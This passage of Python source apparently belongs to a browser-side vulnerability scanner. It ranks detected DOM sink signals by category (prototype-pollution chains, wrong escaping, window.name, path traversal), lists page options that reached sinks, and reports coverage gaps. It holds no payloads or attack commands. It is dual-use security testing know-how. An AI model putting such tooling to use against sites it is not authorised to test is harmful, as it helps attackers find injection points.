                "errors": [e["message"] + (f"  at {e['stack'].splitlines()[0]}" if e.get("stack") else "") for e in got.of("error") if e["message"] not in {b["message"] for b in self.base.of("error")}]}

    # ------------------------------------------------------------------ results
    def add(self, s: Signal) -> None:
        if self.rp.no_csp and s.status == "runs":
            s.status = "csp"
            s.evidence["policy_off"] = True
        old = self.signals.get(s.id)
        if old is None or STEP[s.status] < STEP[old.status]:
            self.signals[s.id] = s

    def ranked(self) -> list[Signal]:
        # A page fact is only a place to look; something that reached a sink is ahead of it.
        solo = {"api-field", "wording", "pushed", "url-value", "message", "proto-chain", "template", "clean-then-edit", "wrong-escape", "window-name", "path-traversal"}
        return sorted(self.signals.values(), key=lambda s: (STEP[s.status] - 0.5 * bool(s.combines) - (s.niche == "proto-chain") + 3 * (" failed:" in s.evidence.get("before", "")) + 3 * (s.niche == "wording") + 0.4 * (s.niche not in solo) + 0.3 * bool(s.evidence.get("invented")), s.niche, s.title))

    def options_read(self) -> list[dict]:
        """Every option the page looked for and didn't find, with the line that looked. Sink-like names first."""
        def at(e):
            line = re.search(r"([^/\s(]+?)(?:[?#][^\s:)]*)?(:\d+:\d+)", (e.get("stack") or "").split("\n")[0])
            return line.group(1) + line.group(2) if line else ""
        reached = {k[0] for k in self.hits}
        ours = {s.label for s in self.sources.values() if s.niche == "proto-gadget" and s.mark in reached}
        rows = [{"name": n, "at": at(e), "reached_a_sink": n in ours} for n, e in self.learned.get("option", {}).items()]
        return sorted(rows, key=lambda r: (not r["reached_a_sink"], not SINKY.search(r["name"])))

    def coverage(self) -> dict:
        doc = CARDS  # every niche has a card; the report names what was not tested
        return {"replays": self.rp.runs, "failed_replays": dict(self.failed), "unanswered_requests": dict(self.unanswered.most_common()),
                "recording_gaps": self.rec.gaps, "eval_floods": sorted(self.floods), "trap_trouble": sorted(self.trap_trouble), "no_csp": self.rp.no_csp,
                "own_code_blocked": any(b["blocked"] in ("inline", "eval") for b in self.base.of("csp")), "named_missing": [n for n in self.rp.named if n not in self.named_seen],
                "named_quiet": [n for n in self.rp.named if n in self.named_seen and not any(h.kind == "named" and h.sink.startswith(n + "()") for h in self.hits.values())], "stages_not_run": self.not_run, "bodies_missing_from_capture": self.rec.missing_bodies, "broke_the_page_alone": self.unstable, "unset_options_read": self.options_read(),
                "nodes": {"live": self.rec.live_nodes, "replay": self.base.final.get("nodes")}, "niches": len(doc), **self.stats,
                "exhaustive": False,
                "not_covered": ["values the page hashes or re-encodes", "binary WebSocket messages",
                                "other sites' frames", "views this recording never loaded", "server-side reflection (use xss_canary_mapper.py)"]}
